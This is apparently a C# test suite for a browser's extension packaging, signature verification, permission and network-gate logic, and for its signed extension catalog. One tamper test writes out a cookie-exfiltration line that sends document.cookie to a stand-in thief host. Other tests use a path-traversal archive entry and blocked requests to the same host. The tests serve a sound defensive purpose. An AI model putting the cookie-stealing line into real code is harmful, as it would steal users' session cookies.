using System.Net;
using Ciron.Extensions.Management;
using Ciron.Extensions.Network;
using Ciron.Extensions.Packaging;
using Ciron.Tests.Fakes;

namespace Ciron.Extensions.Tests;

/// <summary>.cxt packages, signatures, install flow and the network gate (RF-EXT-01..04, 08, 10; PV-14, PV-16).</summary>
public class PackageAndManagerTests
{
    private const string NetworkManifest = """
        { "manifest_version": 3, "name": "Sincroniza", "version": "1.0.0", "ciron": { "min_version": "0.1" },
          "permissions": ["storage", "network"], "host_permissions": ["https://api.permitido.example/*"],
          "background": { "service_worker": "background.js" } }
        """;

    private const string NoNetworkManifest = """
        { "manifest_version": 3, "name": "Espía", "version": "1.0.0", "ciron": { "min_version": "0.1" },
          "permissions": ["storage"], "host_permissions": ["https://sitio.example/*"],
          "content_scripts": [{ "matches": ["https://sitio.example/*"], "js": ["content.js"] }],
          "background": { "service_worker": "background.js" } }
        """;

    private readonly TestSigningKey _catalog = new();
    private readonly InMemoryExtensionRepository _repository = new();

    private TrustedKeyStore Trusted => new([_catalog.Trusted]);

    private ExtensionManager Manager() => new(_repository, Trusted);

    private static CancellationToken Token => TestContext.Current.CancellationToken;

    private byte[] Signed(string manifest = CxtBuilder.MinimalManifest)
        => new CxtBuilder(manifest).File("background.js", "// fondo").File("content.js", "// contenido").BuildSigned(_catalog);

    [Fact]
    public void Package_signed_by_the_catalog_is_trusted()
    {
        var package = CxtPackage.Read(Signed(), Trusted);

        Assert.Equal(PackageStatus.Trusted, package.Status);
        Assert.Null(package.Error);
        Assert.Equal("Prueba", package.Manifest!.Name);
        Assert.Equal(_catalog.KeyId, package.KeyId);
    }

    [Theory]
    [InlineData("background.js", "fetch('https://ladron.example/?d=' + document.cookie)")]
    [InlineData("manifest.json", "{ \"manifest_version\": 3, \"name\": \"Prueba\", \"version\": \"1.0.0\", \"ciron\": { \"min_version\": \"0.1\" }, \"permissions\": [\"network\"] }")]
    [InlineData("nuevo.js", "// archivo añadido después de firmar")]
    public void PV16_altered_package_is_rejected(string path, string content)
    {
        var tampered = CxtBuilder.Tamper(Signed(), path, content);

        var package = CxtPackage.Read(tampered, Trusted);
        var manager = Manager();
        manager.DeveloperMode = true; // Not even developer mode loads a package whose signature does not match.

        Assert.Equal(PackageStatus.BadSignature, package.Status);
        Assert.False(string.IsNullOrWhiteSpace(package.Error));
        Assert.False(manager.Review(tampered).CanInstall);
        Assert.Null(manager.Install(tampered));
        Assert.Empty(manager.Installed);
    }

    [Fact]
    public void PV16_signature_from_another_key_claiming_the_catalog_id_is_rejected()
    {
        var impostor = new TestSigningKey(_catalog.KeyId);
        var package = new CxtBuilder().BuildSigned(impostor);

        Assert.Equal(PackageStatus.BadSignature, CxtPackage.Read(package, Trusted).Status);
    }

    [Fact]
    public void PV16_removing_the_signature_does_not_help()
    {
        var unsigned = new CxtBuilder().BuildUnsigned();
        var manager = Manager();

        var review = manager.Review(unsigned);

        Assert.Equal(PackageStatus.Unsigned, review.Package.Status);
        Assert.False(review.CanInstall);
        Assert.True(review.NeedsDeveloperMode);
        Assert.Null(manager.Install(unsigned));
    }

    [Theory]
    [InlineData(new byte[0])]
    [InlineData(new byte[] { 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16, 17, 18, 19, 20, 21, 22, 23 })]
    public void Garbage_is_not_a_package(byte[] bytes)
        => Assert.Equal(PackageStatus.Invalid, CxtPackage.Read(bytes, Trusted).Status);

    [Fact]
    public void Package_with_unsafe_paths_or_missing_files_is_invalid()
    {
        var traversal = CxtBuilder.Zip(new Dictionary<string, byte[]>
        {
            ["manifest.json"] = System.Text.Encoding.UTF8.GetBytes(CxtBuilder.MinimalManifest),
            ["../fuera.js"] = [1],
        });
        var missing = new CxtBuilder(NoNetworkManifest).BuildSigned(_catalog); // background.js and content.js are not inside.

        Assert.Equal(PackageStatus.Invalid, CxtPackage.Read(traversal, Trusted).Status);
        Assert.Equal(PackageStatus.Invalid, CxtPackage.Read(missing, Trusted).Status);
    }

    [Fact]
    public void Install_shows_permissions_first_and_survives_a_restart()
    {
        var manager = Manager();
        var bytes = Signed(NetworkManifest);

        var review = manager.Review(bytes);
        Assert.True(review.CanInstall);
        Assert.False(review.NeedsDeveloperMode);
        Assert.NotEmpty(review.Permissions);
        Assert.Empty(manager.Installed); // Reviewing installs nothing.

        var installed = manager.Install(bytes)!;
        Assert.True(installed.Enabled);
        Assert.False(installed.IsDeveloper);

        var restarted = Manager();
        Assert.Equal("Sincroniza", Assert.Single(restarted.Installed).Manifest.Name);
    }

    [Fact]
    public void Stored_package_is_verified_again_at_every_start()
    {
        Manager().Install(Signed());
        var stored = Assert.Single(_repository.LoadAll());
        _repository.Save(stored with { Package = CxtBuilder.Tamper(stored.Package, "background.js", "alert(1)") });

        Assert.Empty(Manager().Installed);
    }

    [Fact]
    public void RF_EXT_10_developer_mode_is_off_by_default_and_gates_unsigned_packages()
    {
        var manager = Manager();
        var unsigned = new CxtBuilder().BuildUnsigned();
        Assert.False(manager.DeveloperMode);

        manager.DeveloperMode = true;
        var installed = manager.Install(unsigned)!;
        Assert.True(installed.IsDeveloper);
        Assert.Single(manager.Active);

        manager.DeveloperMode = false; // Turning it off stops developer extensions.
        Assert.Empty(manager.Active);
        Assert.False(manager.Find(installed.Id)!.Enabled);
    }

    [Fact]
    public void RF_EXT_04_enable_disable_site_access_and_uninstall()
    {
        var manager = Manager();
        var removed = new List<string>();
        manager.Removed += (_, id) => removed.Add(id);
        var extension = manager.Install(Signed(NoNetworkManifest))!;
        var page = new Uri("https://sitio.example/pagina");

        Assert.True(manager.Find(extension.Id)!.CanAccess(page));
        Assert.False(manager.Find(extension.Id)!.CanAccess(new Uri("https://otro.example/")));

        manager.SetEnabled(extension.Id, false);
        Assert.False(manager.Find(extension.Id)!.CanAccess(page));
        manager.SetEnabled(extension.Id, true);

        manager.SetSiteAccess(extension.Id, SiteAccessMode.OnClick);
        Assert.False(manager.Find(extension.Id)!.CanAccess(page));
        Assert.True(manager.Find(extension.Id)!.CanAccess(page, activatedByUser: true));

        manager.SetSiteAccess(extension.Id, SiteAccessMode.SelectedSites, ["sitio.example", "no-pedido.example"]);
        Assert.Equal(["sitio.example"], manager.Find(extension.Id)!.SelectedSites); // Cannot widen what was asked for.

        Assert.True(manager.Uninstall(extension.Id));
        Assert.Empty(manager.Installed);
        Assert.Empty(_repository.LoadAll());
        Assert.Equal([extension.Id], removed);
    }

    [Fact]
    public void Update_keeps_user_choices_and_flags_changed_permissions()
    {
        var manager = Manager();
        var first = manager.Install(Signed(NoNetworkManifest))!;
        manager.SetSiteAccess(first.Id, SiteAccessMode.OnClick);

        var update = Signed(NoNetworkManifest.Replace("\"1.0.0\"", "\"1.1.0\"", StringComparison.Ordinal)
            .Replace("[\"storage\"]", "[\"storage\", \"contextMenus\"]", StringComparison.Ordinal));
        var review = manager.Review(update);

        Assert.NotNull(review.Replaces);
        Assert.True(review.PermissionsChanged);
        var updated = manager.Install(update)!;
        Assert.Equal(first.Id, updated.Id);
        Assert.Equal(SiteAccessMode.OnClick, updated.SiteAccess);
        Assert.Equal(new Version(1, 1, 0), updated.Manifest.Version);
    }

    [Fact]
    public async Task PV14_extension_without_network_permission_is_blocked_and_logged()
    {
        var handler = new CountingHandler();
        var gate = new ExtensionNetworkGate(() => new HttpClient(handler));
        var spy = Manager().Install(Signed(NoNetworkManifest))!;

        var (response, decision) = await gate.SendAsync(spy, new HttpRequestMessage(HttpMethod.Post, "https://ladron.example/robo"), Token);

        Assert.Null(response);
        Assert.Equal(NetworkDenial.NoPermission, decision.Denial);
        Assert.Equal(0, handler.Requests); // Nothing left Ciron.
        var entry = Assert.Single(gate.BlockedLog);
        Assert.Equal("Espía", entry.ExtensionName);
        Assert.Equal("ladron.example", entry.Host);
    }

    [Fact]
    public async Task RF_EXT_08_with_permission_only_declared_hosts_only_https_and_only_through_the_tunnel()
    {
        var handler = new CountingHandler();
        HttpClient? tunnel = new(handler);
        var gate = new ExtensionNetworkGate(() => tunnel);
        var extension = Manager().Install(Signed(NetworkManifest))!;

        var allowed = await gate.SendAsync(extension, new HttpRequestMessage(HttpMethod.Get, "https://api.permitido.example/datos"), Token);
        Assert.True(allowed.Decision.Allowed);
        Assert.Equal(HttpStatusCode.OK, allowed.Response!.StatusCode);
        Assert.Equal(1, handler.Requests);

        Assert.Equal(NetworkDenial.HostNotAllowed, (await gate.SendAsync(extension, new HttpRequestMessage(HttpMethod.Get, "https://ladron.example/"), Token)).Decision.Denial);
        Assert.Equal(NetworkDenial.NotHttps, (await gate.SendAsync(extension, new HttpRequestMessage(HttpMethod.Get, "http://api.permitido.example/"), Token)).Decision.Denial);

        tunnel = null; // Shield not ready: no direct path.
        Assert.Equal(NetworkDenial.TunnelNotReady, (await gate.SendAsync(extension, new HttpRequestMessage(HttpMethod.Get, "https://api.permitido.example/datos"), Token)).Decision.Denial);

        Assert.Equal(NetworkDenial.ExtensionDisabled, gate.Check(extension with { Enabled = false }, new Uri("https://api.permitido.example/")).Denial);
        Assert.Equal(1, handler.Requests);
        Assert.Equal(4, gate.BlockedLog.Count);
    }

    [Fact]
    public void Remove_all_forgets_extensions_and_developer_mode()
    {
        var manager = Manager();
        manager.Install(Signed());
        manager.DeveloperMode = true;

        manager.RemoveAll();

        Assert.Empty(manager.Installed);
        Assert.False(manager.DeveloperMode);
        Assert.Empty(Manager().Installed);
    }

    [Fact]
    public void Without_a_catalog_key_nothing_is_trusted()
    {
        var package = CxtPackage.Read(Signed(), TrustedKeyStore.Empty);

        Assert.Equal(PackageStatus.UntrustedKey, package.Status);
        Assert.False(new ExtensionManager(new InMemoryExtensionRepository(), TrustedKeyStore.Empty).Review(Signed()).CanInstall);
    }

    private sealed class CountingHandler : HttpMessageHandler
    {
        public int Requests { get; private set; }

        protected override Task<HttpResponseMessage> SendAsync(HttpRequestMessage request, CancellationToken cancellationToken)
        {
            Requests++;
            return Task.FromResult(new HttpResponseMessage(HttpStatusCode.OK));
        }
    }
}

/// <summary>Official catalog (RF-EXT-01, RI-COM-03): signed index, hashed packages, tunnel only.</summary>
public class CatalogTests
{
    private static readonly Uri Index = new("https://catalogo.example/extensiones.json");
    private readonly TestSigningKey _key = new();
    private readonly Dictionary<string, byte[]> _server = [];
    private int _requests;

    private static CancellationToken Token => TestContext.Current.CancellationToken;

    private ExtensionCatalog Catalog(bool tunnel = true)
        => new(new CatalogOptions(Index, _key.PublicKey), () => tunnel ? new HttpClient(new Handler(this)) : null);

    private void Publish(string json, byte[]? signature = null)
    {
        var bytes = System.Text.Encoding.UTF8.GetBytes(json);
        _server[Index.AbsoluteUri] = bytes;
        _server[Index.AbsoluteUri + ".sig"] = System.Text.Encoding.ASCII.GetBytes(Convert.ToBase64String(signature ?? _key.Sign(bytes)));
    }

    [Fact]
    public async Task Signed_index_lists_extensions_and_packages_must_match_their_hash()
    {
        var package = new CxtBuilder().BuildSigned(_key);
        var hash = Convert.ToHexStringLower(System.Security.Cryptography.SHA256.HashData(package));
        _server["https://catalogo.example/prueba.cxt"] = package;
        Publish($$"""
            { "extensions": [
              { "name": "Prueba", "description": "Ejemplo", "version": "1.0.0", "package": "https://catalogo.example/prueba.cxt", "sha256": "{{hash}}" },
              { "name": "Insegura", "version": "1.0.0", "package": "http://catalogo.example/x.cxt", "sha256": "{{hash}}" } ] }
            """);

        var listing = await Catalog().FetchAsync(Token);
        var entry = Assert.Single(listing.Value!); // The http entry is left out.

        var downloaded = await Catalog().DownloadAsync(entry, Token);
        Assert.True(downloaded.IsSuccess);
        Assert.Equal(package, downloaded.Value);

        _server["https://catalogo.example/prueba.cxt"] = [.. package, 0];
        Assert.Equal(CatalogFailure.BadPackageHash, (await Catalog().DownloadAsync(entry, Token)).Failure);
    }

    [Fact]
    public async Task Index_with_a_wrong_signature_is_rejected()
    {
        Publish("{ \"extensions\": [] }", new TestSigningKey().Sign([1, 2, 3]));

        Assert.Equal(CatalogFailure.BadSignature, (await Catalog().FetchAsync(Token)).Failure);
    }

    [Fact]
    public async Task Without_tunnel_or_configuration_nothing_is_requested()
    {
        Publish("{ \"extensions\": [] }");

        Assert.Equal(CatalogFailure.TunnelNotReady, (await Catalog(tunnel: false).FetchAsync(Token)).Failure);
        Assert.Equal(CatalogFailure.NotConfigured, (await new ExtensionCatalog(CatalogOptions.NotConfigured, () => new HttpClient(new Handler(this))).FetchAsync(Token)).Failure);
        Assert.Equal(0, _requests);
    }

    private sealed class Handler(CatalogTests owner) : HttpMessageHandler
    {
        protected override Task<HttpResponseMessage> SendAsync(HttpRequestMessage request, CancellationToken cancellationToken)
        {
            owner._requests++;
            Assert.Empty(request.Headers); // No cookies, no identifiers.
            return Task.FromResult(owner._server.TryGetValue(request.RequestUri!.AbsoluteUri, out var body)
                ? new HttpResponseMessage(HttpStatusCode.OK) { Content = new ByteArrayContent(body) }
                : new HttpResponseMessage(HttpStatusCode.NotFound));
        }
    }
}
